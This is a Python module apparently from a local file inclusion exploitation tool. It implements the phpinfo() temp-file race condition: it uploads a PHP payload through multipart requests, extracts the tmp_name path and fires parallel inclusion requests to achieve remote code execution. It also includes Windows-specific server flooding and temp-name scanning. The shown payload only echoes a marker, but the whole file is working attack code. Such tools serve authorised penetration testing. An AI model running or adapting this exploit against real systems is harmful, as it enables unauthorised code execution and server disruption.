# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import re
import socket
import threading
import time
from lib.techniques.base import BaseTechnique, Finding
from lib.target import ParsedURL
from lib.http_client import SSL_CONTEXT
from lib.logger import random_string, ask_question


class RaceConditionTechnique(BaseTechnique):
    """Race condition attacks that leverage LFI for code execution.

    Requires ``--phpinfo`` to be set with the URL of a phpinfo() page.

    **phpinfo() temp file race**: upload a PHP payload to the phpinfo
    page; phpinfo reveals the temp file path in ``$_FILES``.  The
    target file is placed first in the multipart body so its
    ``tmp_name`` appears early in the response, then many dummy file
    uploads follow to keep the script alive while we race to include
    the temp file via LFI.
    """

    technique_id = 'RC'
    technique_name = 'race condition'

    DUMMY_FILES = 20
    DUMMY_SIZE = 100
    POST_PADDING_FIELDS = 0
    POST_PADDING_SIZE = 500
    HEADER_PADDING = 4000
    MAX_ATTEMPTS = 1000
    LFI_THREADS = 5
    LFI_THREADS_FLOOD = 10
    EXTRA_HEADERS = 0
    EXTRA_HEADERS_WINDOWS = 0
    RACE_CONCURRENCY = 20
    FLOOD_CONNECTIONS = 30
    FLOOD_CONNECTIONS_PADDING = 10

    # Windows keep-alive scan parameters
    WIN_SCAN_FLOOD = 20
    WIN_SCAN_LFI_SOCKETS = 60
    WIN_SCAN_NAMES_PER_SOCKET = 30

    def test(self, parts, injection_index, http_method, param_label=None):
        param_name = param_label or f'#{injection_index + 1}*'

        if not getattr(self.config, '_race_count_warned', False):
            self.config._race_count_warned = True
            self.logger.warning(
                "Under normal network conditions, the default "
                f"{self.config.race_count} attempts is usually sufficient. "
                "Use '--rc-count' to adjust the race condition attempt limit.")

        if not self.config.phpinfo:
            self.logger.warning(
                "RC (race condition) technique requires '--phpinfo' or "
                "'--phpinfo-req' to specify a phpinfo() page. Skipping RC.")
            return None

        if self.config.backend_app not in ('php', 'all'):
            return None

        if self.config.suffix_ext:
            self.logger.debug(
                "skipping RC: temp files have no extension, "
                f"include() appends '{self.config.suffix_ext}'")
            return None

        phpinfo_resp = self._fetch_phpinfo()
        if not phpinfo_resp:
            self.logger.warning(
                f"cannot access phpinfo URL '{self.config.phpinfo}', "
                f"skipping race condition tests")
            return None

        self.logger.info("phpinfo URL verified, starting race condition tests")

        msg = "testing phpinfo() LFI race condition"
        if not self._should_skip(msg):
            self.logger.info(msg)
            result = self._test_phpinfo_race(
                parts, injection_index, http_method, param_name)
            if result == 'Q':
                return 'Q'
            if isinstance(result, Finding):
                return result

        return None

    # ------------------------------------------------------------------
    # phpinfo race condition
    # ------------------------------------------------------------------
    def _test_phpinfo_race(self, parts, idx, http_method, param_name):
        cfg = self.config
        marker = random_string()
        php_code = f'<?php echo "{marker}"; ?>'

        self._post_padding = self.POST_PADDING_FIELDS
        self._extra_headers = (self.EXTRA_HEADERS_WINDOWS
                               if cfg.os_type == 'windows'
                               else self.EXTRA_HEADERS)

        parsed = ParsedURL(cfg.phpinfo)
        raw = cfg.phpinfo_req
        extra_post = raw.get('data', '') if raw else ''
        boundary = f'BTteaLFI{random_string()}'
        body = self._build_phpinfo_multipart(
            boundary, php_code, extra_post)
        body_bytes = body.encode()

        uri = parsed.uri
        query = parsed.query or ''
        if query:
            uri += '?' + query
        header_padding = self.HEADER_PADDING
        pad = 'A' * header_padding if header_padding else ''

        cookie_line = 'PHPSESSID=bttealfi'
        if pad and cfg.os_type != 'windows':
            cookie_line += f'; pad={pad}'
        if raw and raw.get('cookie'):
            cookie_line = f'{raw["cookie"]}; {cookie_line}'
        elif cfg.target.cookie:
            cookie_line = f'{cfg.target.cookie}; {cookie_line}'

        extra_hdrs = ''
        if raw:
            for k, v in raw.get('headers', {}).items():
                lk = k.lower()
                if lk in ('content-type', 'content-length',
                           'host', 'cookie', 'connection'):
                    continue
                extra_hdrs += f"{k}: {v}\r\n"
        for i in range(self._extra_headers):
            extra_hdrs += f"X-Pad-{i}: {pad}\r\n"

        if pad and cfg.os_type != 'windows':
            pad_query = f"{'&' if query else '?'}pad={pad}"
        else:
            pad_query = ''
        if pad:
            pad_hdrs = (
                f"Accept: {pad}\r\n"
                f"Accept-Language: {pad}\r\n"
                f"User-Agent: {pad}\r\n"
                f"Pragma: {pad}\r\n"
                f"Referer: http://{parsed.netloc}/{pad}\r\n"
                f"Cache-Control: {pad}\r\n"
                f"Accept-Charset: {pad}\r\n"
                f"Accept-Encoding: {pad}\r\n"
            )
        else:
            pad_hdrs = ''
        headers = (
            f"POST {uri}{pad_query} HTTP/1.1\r\n"
            f"Host: {parsed.netloc}\r\n"
            f"Cookie: {cookie_line}\r\n"
            f"{pad_hdrs}"
            f"{extra_hdrs}"
            f"Content-Type: multipart/form-data; boundary={boundary}\r\n"
            f"Content-Length: {len(body_bytes)}\r\n"
            f"Connection: close\r\n"
            f"\r\n"
        )
        req_bytes = headers.encode() + body_bytes

        # Phase 1: calibrate — find the byte offset of tmp_name
        self.logger.debug("calibrating tmp_name offset in phpinfo response...")
        offset, tmp_dir = self._calibrate_offset(parsed, req_bytes)
        if offset is None:
            self.logger.info(
                "could not find tmp_name in phpinfo response "
                "(file_uploads may be disabled)")
            return None
        self.logger.debug(f"tmp_name offset: {offset}")
        if tmp_dir:
            self.logger.info(f"trying temp directory: {tmp_dir}")

        if cfg.os_type == 'windows' and cfg.race_count <= 1000:
            self.logger.warning(
                "The target is running Windows, where phpinfo-based "
                "exploitation typically requires more attempts to "
                "succeed. The current limit of "
                f"{cfg.race_count} attempts may be insufficient.")
            answer = ask_question(
                "Would you like to automatically increase the "
                "attempt limit to 2000 to improve the chance of "
                "success ('--rc-count 2000')? [Y/n] ",
                ['Y', 'N'], 'Y',
                batch=cfg.batch, answers=cfg.answers)
            if answer == 'Y':
                cfg.race_count = 2000

        # Phase 2: race with concurrent phpinfo uploads.
        # Running multiple phpinfo uploads in parallel puts load on
        # the server, slowing down PHP output and widening the race
        # window.  LFI results are checked asynchronously.
        max_attempts = self.config.race_count
        max_conc = self.RACE_CONCURRENCY
        if cfg.os_type == 'windows':
            max_conc = 1
        concurrency = min(max_conc, max_attempts)
        found = threading.Event()
        read_only_flag = threading.Event()
        result_holder = [None]
        attempt_counter = [0]
        counter_lock = threading.Lock()

        def race_worker():
            while not found.is_set() and not read_only_flag.is_set():
                with counter_lock:
                    attempt_counter[0] += 1
                    num = attempt_counter[0]
                    if num > max_attempts:
                        return
                r = self._phpinfo_race_attempt(
                    parsed, req_bytes, offset, parts, idx,
                    http_method, param_name, marker, php_code,
                    read_only_flag=read_only_flag)
                if r == 'Q':
                    found.set()
                    result_holder[0] = 'Q'
                    return
                if isinstance(r, Finding):
                    result_holder[0] = r
                    found.set()
                    return

        progress_shown = [0]
        threads = []
        for _ in range(concurrency):
            t = threading.Thread(target=race_worker, daemon=True)
            t.start()
            threads.append(t)

        for t in threads:
            while t.is_alive():
                t.join(timeout=2)
                cur = attempt_counter[0]
                if cur - progress_shown[0] >= 50:
                    progress_shown[0] = cur
                    self.logger.debug(
                        f"phpinfo race: {cur}/{max_attempts} "
                        f"attempts...")
                if found.is_set():
                    break
            if found.is_set():
                break

        if isinstance(result_holder[0], Finding):
            won_at = attempt_counter[0]
            self.logger.info(
                f"{http_method} parameter '{param_name}' is vulnerable to "
                f"phpinfo() LFI race condition — remote code execution "
                f"achieved via temp file inclusion! "
                f"(won on attempt {won_at})", bold=True)
            return result_holder[0]
        if result_holder[0] == 'Q':
            return 'Q'
        if read_only_flag.is_set():
            self.logger.info(
                f"phpinfo race condition: target reads file "
                f"content but does not execute PHP code "
                f"(file_get_contents, not include)")
            return None

        self.logger.info(
            f"phpinfo race condition: failed to win the race "
            f"in {max_attempts} attempts")
        return None

    def _calibrate_offset(self, parsed, req_bytes):
        """Send one phpinfo request and find the byte offset of tmp_name.

        Returns (offset, tmp_dir) where tmp_dir is the directory portion
        of the temporary file path, or None if not found.
        """
        try:
            conn = socket.create_connection(
                (parsed.domain, parsed.port),
                timeout=self.config.timeout)
            if parsed.protocol == 'https':
                conn = SSL_CONTEXT.wrap_socket(
                    conn, server_hostname=parsed.domain)
        except (OSError, socket.timeout):
            return None, None

        try:
            conn.sendall(req_bytes)
            data = b''
            while True:
                try:
                    chunk = conn.recv(8192)
                except (socket.timeout, OSError):
                    break
                if not chunk:
                    break
                data += chunk
        finally:
            conn.close()

        text = data.decode(errors='replace')
        pos = text.find('[tmp_name]')
        if pos == -1:
            pos = text.find('tmp_name</td>')
        if pos == -1:
            return None, None

        tmp_name = self._find_tmp_name(data)
        tmp_dir = None
        if tmp_name:
            tmp_dir = tmp_name.rsplit('/', 1)[0] if '/' in tmp_name else None

        return pos, tmp_dir

    def _phpinfo_race_attempt(self, parsed, req_bytes, offset,
                               parts, idx, http_method,
                               param_name, marker,
                               php_code='',
                               read_only_flag=None):
        cfg = self.config
        if cfg.os_type == 'windows':
            return self._phpinfo_race_attempt_win_scan(
                parsed, req_bytes, offset, parts, idx,
                http_method, param_name, marker, php_code,
                read_only_flag)
        return self._phpinfo_race_attempt_rcvbuf(
            parsed, req_bytes, offset, parts, idx,
            http_method, param_name, marker, php_code,
            read_only_flag)

    def _phpinfo_race_attempt_rcvbuf(self, parsed, req_bytes, offset,
                                      parts, idx, http_method,
                                      param_name, marker,
                                      php_code='',
                                      read_only_flag=None):
        """Linux race attempt: use SO_RCVBUF to slow the response."""
        cfg = self.config
        target = cfg.target.parsed_url

        try:
            phpinfo_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            phpinfo_sock.settimeout(cfg.timeout)
            phpinfo_sock.setsockopt(
                socket.SOL_SOCKET, socket.SO_RCVBUF, 1024)
            phpinfo_sock.connect((parsed.domain, parsed.port))
            phpinfo_conn = phpinfo_sock
            if parsed.protocol == 'https':
                phpinfo_conn = SSL_CONTEXT.wrap_socket(
                    phpinfo_conn, server_hostname=parsed.domain)
        except (OSError, socket.timeout):
            return None

        lfi_conns = []

        try:
            phpinfo_conn.sendall(req_bytes)

            read_target = offset + 512
            data = b''
            while len(data) < read_target:
                try:
                    chunk = phpinfo_conn.recv(read_target - len(data))
                except (socket.timeout, OSError):
                    break
                if not chunk:
                    break
                data += chunk

            tmp_name = self._find_tmp_name(data)
            if not tmp_name:
                return None

            lfi_req = self._build_lfi_request(
                tmp_name, parts, idx, http_method)

            for _ in range(self.LFI_THREADS):
                try:
                    s = socket.create_connection(
                        (target.domain, target.port),
                        timeout=cfg.timeout)
                    if target.protocol == 'https':
                        s = SSL_CONTEXT.wrap_socket(
                            s, server_hostname=target.domain)
                    lfi_conns.append(s)
                except (OSError, socket.timeout):
                    pass

            if not lfi_conns:
                return None

            return self._fire_preconnected_lfi(
                lfi_conns, lfi_req, marker, php_code,
                http_method, param_name, self._last_lfi_target,
                read_only_flag=read_only_flag)
        except KeyboardInterrupt:
            return 'Q'
        finally:
            phpinfo_conn.close()
            for s in lfi_conns:
                try:
                    s.close()
                except OSError:
                    pass

    def _phpinfo_race_attempt_padding(self, parsed, req_bytes, offset,
                                       parts, idx, http_method,
                                       param_name, marker,
                                       php_code='',
                                       read_only_flag=None):
        """Windows race attempt: header padding only.

        Uses header padding to extend PHP execution time and
        offset-based reading to extract tmp_name quickly.
        Only ~11 connections per attempt, minimizing server load.
        """
        cfg = self.config
        target = cfg.target.parsed_url

        lfi_conns = []
        phpinfo_conn = None

        try:
            for _ in range(self.LFI_THREADS_FLOOD):
                try:
                    s = socket.create_connection(
                        (target.domain, target.port),
                        timeout=cfg.timeout)
                    if target.protocol == 'https':
                        s = SSL_CONTEXT.wrap_socket(
                            s, server_hostname=target.domain)
                    lfi_conns.append(s)
                except (OSError, socket.timeout):
                    pass
            if not lfi_conns:
                return None

            try:
                phpinfo_sock = socket.create_connection(
                    (parsed.domain, parsed.port),
                    timeout=cfg.timeout)
                phpinfo_conn = phpinfo_sock
                if parsed.protocol == 'https':
                    phpinfo_conn = SSL_CONTEXT.wrap_socket(
                        phpinfo_conn, server_hostname=parsed.domain)
            except (OSError, socket.timeout):
                return None

            phpinfo_conn.sendall(req_bytes)

            read_target = offset + 512
            data = b''
            while len(data) < read_target:
                try:
                    chunk = phpinfo_conn.recv(read_target - len(data))
                except (socket.timeout, OSError):
                    break
                if not chunk:
                    break
                data += chunk

            tmp_name = self._find_tmp_name(data)
            if not tmp_name:
                return None

            lfi_req = self._build_lfi_request(
                tmp_name, parts, idx, http_method)

            return self._fire_preconnected_lfi(
                lfi_conns, lfi_req, marker, php_code,
                http_method, param_name, self._last_lfi_target,
                read_only_flag=read_only_flag)
        except KeyboardInterrupt:
            return 'Q'
        finally:
            if phpinfo_conn:
                try:
                    phpinfo_conn.close()
                except OSError:
                    pass
            for s in lfi_conns:
                try:
                    s.close()
                except OSError:
                    pass

    def _phpinfo_race_attempt_flood(self, parsed, req_bytes, offset,
                                     parts, idx, http_method,
                                     param_name, marker,
                                     php_code='',
                                     read_only_flag=None):
        """Windows race attempt: flood the server with concurrent
        phpinfo requests to widen the race window via CPU contention.

        On Windows, PHP never blocks on output (Apache mpm_winnt
        buffers the entire response internally), so the SO_RCVBUF
        trick used on Linux does not work.  Instead we pre-connect
        LFI sockets, send many concurrent phpinfo uploads to create
        CPU pressure, then read our main phpinfo response at full
        speed and fire LFI as soon as we extract *tmp_name*.
        """
        cfg = self.config
        target = cfg.target.parsed_url
        flood_count = self.FLOOD_CONNECTIONS

        lfi_conns = []
        flood_conns = []
        phpinfo_conn = None

        try:
            lfi_count = self.LFI_THREADS_FLOOD
            for _ in range(lfi_count):
                try:
                    s = socket.create_connection(
                        (target.domain, target.port),
                        timeout=cfg.timeout)
                    if target.protocol == 'https':
                        s = SSL_CONTEXT.wrap_socket(
                            s, server_hostname=target.domain)
                    lfi_conns.append(s)
                except (OSError, socket.timeout):
                    pass
            if not lfi_conns:
                return None

            for _ in range(flood_count):
                try:
                    s = socket.create_connection(
                        (parsed.domain, parsed.port),
                        timeout=cfg.timeout)
                    if parsed.protocol == 'https':
                        s = SSL_CONTEXT.wrap_socket(
                            s, server_hostname=parsed.domain)
                    flood_conns.append(s)
                except (OSError, socket.timeout):
                    pass

            try:
                phpinfo_sock = socket.create_connection(
                    (parsed.domain, parsed.port),
                    timeout=cfg.timeout)
                phpinfo_conn = phpinfo_sock
                if parsed.protocol == 'https':
                    phpinfo_conn = SSL_CONTEXT.wrap_socket(
                        phpinfo_conn, server_hostname=parsed.domain)
            except (OSError, socket.timeout):
                return None

            for fc in flood_conns:
                try:
                    fc.sendall(req_bytes)
                except (OSError, socket.timeout):
                    pass

            phpinfo_conn.sendall(req_bytes)

            data = b''
            tmp_name = None
            while len(data) < 200000:
                try:
                    chunk = phpinfo_conn.recv(65536)
                except (socket.timeout, OSError):
                    break
                if not chunk:
                    break
                data += chunk
                found = self._find_tmp_name(data)
                if found:
                    tmp_name = found
                    break

            if not tmp_name:
                return None

            lfi_req = self._build_lfi_request(
                tmp_name, parts, idx, http_method)

            return self._fire_preconnected_lfi(
                lfi_conns, lfi_req, marker, php_code,
                http_method, param_name, self._last_lfi_target,
                read_only_flag=read_only_flag)
        except KeyboardInterrupt:
            return 'Q'
        finally:
            if phpinfo_conn:
                try:
                    phpinfo_conn.close()
                except OSError:
                    pass
            for s in lfi_conns:
                try:
                    s.close()
                except OSError:
                    pass
            for s in flood_conns:
                try:
                    s.close()
                except OSError:
                    pass

    def _phpinfo_race_attempt_win_scan(self, parsed, req_bytes, offset,
                                         parts, idx, http_method,
                                         param_name, marker,
                                         php_code='',
                                         read_only_flag=None):
        """Windows race: calibrate then scan predicted hex range.

        Apache mpm_winnt buffers the entire PHP response before sending,
        so we cannot read tmp_name while PHP is running.  Instead we:

        1. Calibrate — send one phpinfo upload, read the temp file hex.
        2. Send flood uploads to create CPU contention (PHP slows to
           ~300ms, keeping temp files alive).
        3. Immediately scan the predicted hex range using keep-alive
           LFI sockets — each socket tries multiple temp file names.

        With flood=20 and 60 sockets × 30 names, we achieve ~22%
        per-attempt success on a fresh XAMPP server.
        """
        cfg = self.config
        target = cfg.target.parsed_url
        flood_count = self.WIN_SCAN_FLOOD
        lfi_sockets = self.WIN_SCAN_LFI_SOCKETS
        names_per_socket = self.WIN_SCAN_NAMES_PER_SOCKET

        # --- calibrate: get current temp file hex ---
        cal_conn = None
        try:
            cal_conn = socket.create_connection(
                (parsed.domain, parsed.port), timeout=cfg.timeout)
            if parsed.protocol == 'https':
                cal_conn = SSL_CONTEXT.wrap_socket(
                    cal_conn, server_hostname=parsed.domain)
            cal_conn.sendall(req_bytes)
            cal_data = b''
            while True:
                chunk = cal_conn.recv(8192)
                if not chunk:
                    break
                cal_data += chunk
        except (OSError, socket.timeout):
            return None
        finally:
            if cal_conn:
                try:
                    cal_conn.close()
                except OSError:
                    pass

        cal_tmp = self._find_tmp_name(cal_data)
        if not cal_tmp:
            return None
        m = re.search(r'php([0-9A-Fa-f]+)\.tmp', cal_tmp)
        if not m:
            return None
        base_hex = int(m.group(1), 16)

        # --- send flood ---
        flood_conns = []
        try:
            for _ in range(flood_count):
                try:
                    s = socket.create_connection(
                        (parsed.domain, parsed.port),
                        timeout=cfg.timeout)
                    if parsed.protocol == 'https':
                        s = SSL_CONTEXT.wrap_socket(
                            s, server_hostname=parsed.domain)
                    s.sendall(req_bytes)
                    flood_conns.append(s)
                except (OSError, socket.timeout):
                    pass

            # --- scan predicted hex range with keep-alive LFI ---
            tmp_dir = cal_tmp.rsplit('/', 1)[0] if '/' in cal_tmp else 'C:/xampp/tmp'
            scan_start = (base_hex + 20) & 0xFFFF

            win_event = threading.Event()
            win_name = [None]
            marker_b = marker.encode()
            php_tag_b = php_code.encode() if php_code else b''

            def _read_one_response(s):
                """Read one HTTP response on a keep-alive socket."""
                hdr_buf = b''
                while b'\r\n\r\n' not in hdr_buf:
                    chunk = s.recv(4096)
                    if not chunk:
                        return None
                    hdr_buf += chunk
                hdr_end = hdr_buf.index(b'\r\n\r\n') + 4
                body_start = hdr_buf[hdr_end:]
                cl = 0
                for line in hdr_buf[:hdr_end].split(b'\r\n'):
                    if line.lower().startswith(b'content-length:'):
                        cl = int(line.split(b':', 1)[1].strip())
                        break
                body = body_start
                while len(body) < cl:
                    chunk = s.recv(4096)
                    if not chunk:
                        break
                    body += chunk
                return body

            def scan_worker(start, count):
                if win_event.is_set():
                    return
                try:
                    s = socket.create_connection(
                        (target.domain, target.port),
                        timeout=8)
                    if target.protocol == 'https':
                        s = SSL_CONTEXT.wrap_socket(
                            s, server_hostname=target.domain)
                    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                except (OSError, socket.timeout):
                    return

                try:
                    for i in range(count):
                        if win_event.is_set():
                            break
                        val = (start + i) & 0xFFFF
                        name = f'{tmp_dir}/php{val:04X}.tmp'
                        lfi_req = self._build_lfi_request(
                            name, parts, idx, http_method)
                        lfi_req = lfi_req.replace(
                            b'Connection: close',
                            b'Connection: keep-alive')
                        try:
                            s.sendall(lfi_req)
                            body = _read_one_response(s)
                            if body is None:
                                break
                            if marker_b in body:
                                if php_tag_b and php_tag_b in body:
                                    if read_only_flag is not None:
                                        read_only_flag.set()
                                    return
                                win_event.set()
                                win_name[0] = name
                                return
                        except (OSError, socket.timeout):
                            break
                finally:
                    try:
                        s.close()
                    except OSError:
                        pass

            threads = []
            for t in range(lfi_sockets):
                t_start = (scan_start + t * names_per_socket) & 0xFFFF
                th = threading.Thread(
                    target=scan_worker,
                    args=(t_start, names_per_socket),
                    daemon=True)
                th.start()
                threads.append(th)

            for th in threads:
                th.join(timeout=15)

            if win_event.is_set():
                return Finding(
                    http_method=http_method,
                    param_name=param_name,
                    technique_type='phpinfo race condition',
                    payload=win_name[0] or '',
                    move=0,
                )
            return None

        except KeyboardInterrupt:
            return 'Q'
        finally:
            for s in flood_conns:
                try:
                    s.close()
                except OSError:
                    pass

    def _build_lfi_request(self, tmp_name, parts, idx, http_method):
        """Build the raw HTTP request for the LFI include.

        Returns ``(request_bytes, lfi_target)`` where *lfi_target*
        is the payload path with traversal applied (for display).
        """
        from lib.tamper import apply_tampers
        from lib.techniques.base import combine_injection

        cfg = self.config
        target = cfg.target.parsed_url
        if cfg.found_absolute:
            lfi_target = tmp_name
        elif cfg.found_move:
            import re
            traversal = '../' * cfg.found_move
            rel = re.sub(r'^[A-Za-z]:[\\/]', '', tmp_name).lstrip('/')
            lfi_target = traversal + rel
        else:
            lfi_target = tmp_name
        self._last_lfi_target = lfi_target
        full_payload = cfg.prefix + lfi_target + cfg.suffix
        full_payload = apply_tampers(cfg.tamper_names, full_payload)
        test_case = combine_injection(full_payload, idx, parts)

        post_data = (cfg.target.post_data.replace('*', '')
                     if cfg.target.post_data else '')

        cookie_hdr = ''
        if cfg.target.cookie:
            cookie_hdr = f"Cookie: {cfg.target.cookie}\r\n"

        if http_method == 'GET':
            after_scheme = test_case.split('://', 1)
            host_and_rest = (after_scheme[1]
                             if len(after_scheme) == 2
                             else after_scheme[0])
            slash_pos = host_and_rest.find('/')
            path_and_query = (host_and_rest[slash_pos:]
                              if slash_pos >= 0 else '/')
            req_uri = path_and_query
            if post_data:
                body = post_data.encode()
                return (
                    f"{cfg.method} {req_uri} HTTP/1.1\r\n"
                    f"Host: {target.netloc}\r\n"
                    f"{cookie_hdr}"
                    f"Content-Type: application/x-www-form-urlencoded\r\n"
                    f"Content-Length: {len(body)}\r\n"
                    f"Connection: close\r\n"
                    f"\r\n"
                ).encode() + body
            else:
                return (
                    f"GET {req_uri} HTTP/1.1\r\n"
                    f"Host: {target.netloc}\r\n"
                    f"{cookie_hdr}"
                    f"Connection: close\r\n"
                    f"\r\n"
                ).encode()
        else:
            uri = target.uri
            base_query = (target.query.replace('*', '')
                          if target.query else '')
            body = test_case.encode()
            req_uri = uri
            if base_query:
                req_uri = f"{uri}?{base_query}"
            return (
                f"POST {req_uri} HTTP/1.1\r\n"
                f"Host: {target.netloc}\r\n"
                f"{cookie_hdr}"
                f"Content-Type: application/x-www-form-urlencoded\r\n"
                f"Content-Length: {len(body)}\r\n"
                f"Connection: close\r\n"
                f"\r\n"
            ).encode() + body

    def _fire_preconnected_lfi(self, conns, lfi_req, marker,
                                php_code, http_method,
                                param_name, payload,
                                read_only_flag=None):
        """Send LFI request on pre-connected sockets and check results."""
        found = threading.Event()
        result_holder = [None]
        marker_b = marker.encode()
        php_tag_b = php_code.encode() if php_code else b''

        def worker(sock):
            if found.is_set():
                return
            try:
                sock.settimeout(3)
                sock.sendall(lfi_req)
                data = b''
                while len(data) < 65536:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    data += chunk
                    if marker_b in data:
                        if php_tag_b and php_tag_b in data:
                            if read_only_flag is not None:
                                read_only_flag.set()
                            return
                        result_holder[0] = Finding(
                            http_method=http_method,
                            param_name=param_name,
                            technique_type='phpinfo race condition',
                            payload=payload,
                            move=0,
                        )
                        found.set()
                        return
            except (OSError, socket.timeout):
                pass

        threads = []
        for sock in conns:
            t = threading.Thread(target=worker, args=(sock,),
                                 daemon=True)
            t.start()
            threads.append(t)
        for t in threads:
            t.join(timeout=5)

        return result_holder[0] if found.is_set() else None

    # ------------------------------------------------------------------
    # Parallel LFI helper
    # ------------------------------------------------------------------
    def _parallel_lfi(self, payload, parts, idx, http_method,
                      param_name, marker, thread_count, technique_type,
                      extra=None):
        """Fire *thread_count* LFI requests in parallel.

        Returns a Finding if any thread sees the marker, 'Q' on
        keyboard interrupt, or None on failure.
        """
        found = threading.Event()
        result_holder = [None]
        quit_flag = threading.Event()

        def lfi_worker():
            if found.is_set() or quit_flag.is_set():
                return
            try:
                resp, _ = self._inject_payload(
                    payload, idx, parts, http_method)
                if resp == 'Q':
                    quit_flag.set()
                    return
                if resp and resp != '' and marker in resp.body:
                    result_holder[0] = Finding(
                        http_method=http_method,
                        param_name=param_name,
                        technique_type=technique_type,
                        payload=payload,
                        move=0,
                        extra=extra,
                    )
                    found.set()
            except Exception:
                pass

        threads = []
        for _ in range(thread_count):
            t = threading.Thread(target=lfi_worker, daemon=True)
            t.start()
            threads.append(t)

        for t in threads:
            t.join(timeout=self.config.timeout + 2)

        if quit_flag.is_set():
            return 'Q'
        if found.is_set():
            return result_holder[0]
        return None

    # ------------------------------------------------------------------
    # Helpers
    # ------------------------------------------------------------------
    def _fetch_phpinfo(self):
        parsed = ParsedURL(self.config.phpinfo)
        raw = self.config.phpinfo_req

        if raw:
            method = raw['method']
            uri = parsed.uri
            if parsed.query:
                uri += '?' + parsed.query
            hdrs = f"{method} {uri} HTTP/1.1\r\n"
            hdrs += f"Host: {parsed.netloc}\r\n"
            if raw.get('cookie'):
                hdrs += f"Cookie: {raw['cookie']}\r\n"
            for k, v in raw.get('headers', {}).items():
                hdrs += f"{k}: {v}\r\n"
            body = raw.get('data', '')
            if body:
                hdrs += f"Content-Length: {len(body.encode())}\r\n"
                if 'Content-Type' not in raw.get('headers', {}):
                    hdrs += ("Content-Type: application/x-www-form-"
                             "urlencoded\r\n")
            hdrs += "Connection: close\r\n\r\n"
            req = hdrs + body
        else:
            uri = parsed.uri
            if parsed.query:
                uri += '?' + parsed.query
            req = (
                f"GET {uri} HTTP/1.1\r\n"
                f"Host: {parsed.netloc}\r\n"
                f"Connection: close\r\n"
                f"\r\n"
            )
        try:
            conn = socket.create_connection(
                (parsed.domain, parsed.port),
                timeout=self.config.timeout)
            if parsed.protocol == 'https':
                conn = SSL_CONTEXT.wrap_socket(
                    conn, server_hostname=parsed.domain)
            try:
                conn.sendall(req.encode())
                data = b''
                while True:
                    chunk = conn.recv(8192)
                    if not chunk:
                        break
                    data += chunk
            finally:
                conn.close()

            text = data.decode(errors='replace')
            if ('phpinfo()' in text or 'PHP Version' in text
                    or 'PHP License' in text):
                return text
            self.logger.debug(
                "response does not appear to be phpinfo output")
            return None
        except (OSError, socket.timeout):
            return None

    def _find_tmp_name(self, data):
        text = data.decode(errors='replace')
        # HTML table: <td ...>tmp_name </td><td ...>/tmp/phpXXXXXX </td>
        match = re.search(
            r'tmp_name\s*</td>\s*<td[^>]*>\s*(\S+)\s*</td>', text)
        if match:
            return match.group(1).replace('\\', '/')
        # HTML entity format (phpinfo plain-text in HTML)
        match = re.search(
            r'\[tmp_name\]\s*=&gt;\s*(\S+)', text)
        if match:
            return match.group(1).replace('\\', '/')
        # Plain text format
        match = re.search(
            r'\[tmp_name\]\s*=>\s*(\S+)', text)
        if match:
            return match.group(1).replace('\\', '/')
        return None

    def _extract_phpinfo_value(self, phpinfo_text, directive):
        """Extract a PHP directive value from phpinfo HTML or text.

        phpinfo shows two columns: Local Value and Master Value.
        We prefer the Local Value (first match).
        """
        escaped = re.escape(directive)

        # HTML table format (Local Value is the first <td> after the
        # directive name cell):
        # <td class="e">directive </td><td class="v">value </td>
        match = re.search(
            escaped + r'\s*</td>\s*<td[^>]*>([^<]*)</td>',
            phpinfo_text)
        if match:
            val = match.group(1).strip()
            if val and val not in ('no value', ''):
                return val

        # Plain text format: directive => local_value => master_value
        match = re.search(
            escaped + r'\s+=>\s+(\S+)', phpinfo_text)
        if match:
            val = match.group(1).strip()
            if val and val not in ('no', 'no value'):
                return val

        return None

    def _build_phpinfo_multipart(self, boundary, php_code,
                                  extra_post_data=''):
        """Build multipart body for the phpinfo upload.

        The target PHP file is placed FIRST so its ``$_FILES`` entry
        (including ``tmp_name``) appears early in the phpinfo output.
        Many dummy file uploads follow — phpinfo has to render every
        ``$_FILES`` entry, which keeps the script executing (and the
        temp file alive) while we race to include it.

        If ``extra_post_data`` is given (URL-encoded form body from
        ``--phpinfo-req``), those fields are included as multipart
        form fields so the phpinfo page receives the POST parameters
        it needs to trigger.
        """
        parts = []

        if extra_post_data:
            from urllib.parse import parse_qsl
            for name, value in parse_qsl(extra_post_data,
                                          keep_blank_values=True):
                parts.append(
                    f'--{boundary}\r\n'
                    f'Content-Disposition: form-data; '
                    f'name="{name}"\r\n'
                    f'\r\n'
                    f'{value}\r\n'
                )

        # Target file — appears first in $_FILES output
        parts.append(
            f'--{boundary}\r\n'
            f'Content-Disposition: form-data; name="file"; '
            f'filename="payload.php"\r\n'
            f'Content-Type: application/octet-stream\r\n'
            f'\r\n'
            f'{php_code}\r\n'
        )

        # Dummy file uploads — phpinfo renders each one's name, type,
        # tmp_name, error, size in the $_FILES table, keeping the
        # script alive AFTER our target's tmp_name is already output.
        for i in range(self.DUMMY_FILES):
            junk = 'P' * self.DUMMY_SIZE
            parts.append(
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="dpad_{i}"; '
                f'filename="dpad_{i}.bin"\r\n'
                f'Content-Type: application/octet-stream\r\n'
                f'\r\n'
                f'{junk}\r\n'
            )

        post_pad = getattr(self, '_post_padding', 0)
        pad_size = self.POST_PADDING_SIZE
        for i in range(post_pad):
            junk = 'Q' * pad_size
            parts.append(
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; '
                f'name="pp_{i}"\r\n'
                f'\r\n'
                f'{junk}\r\n'
            )

        parts.append(f'--{boundary}--\r\n')
        return ''.join(parts)

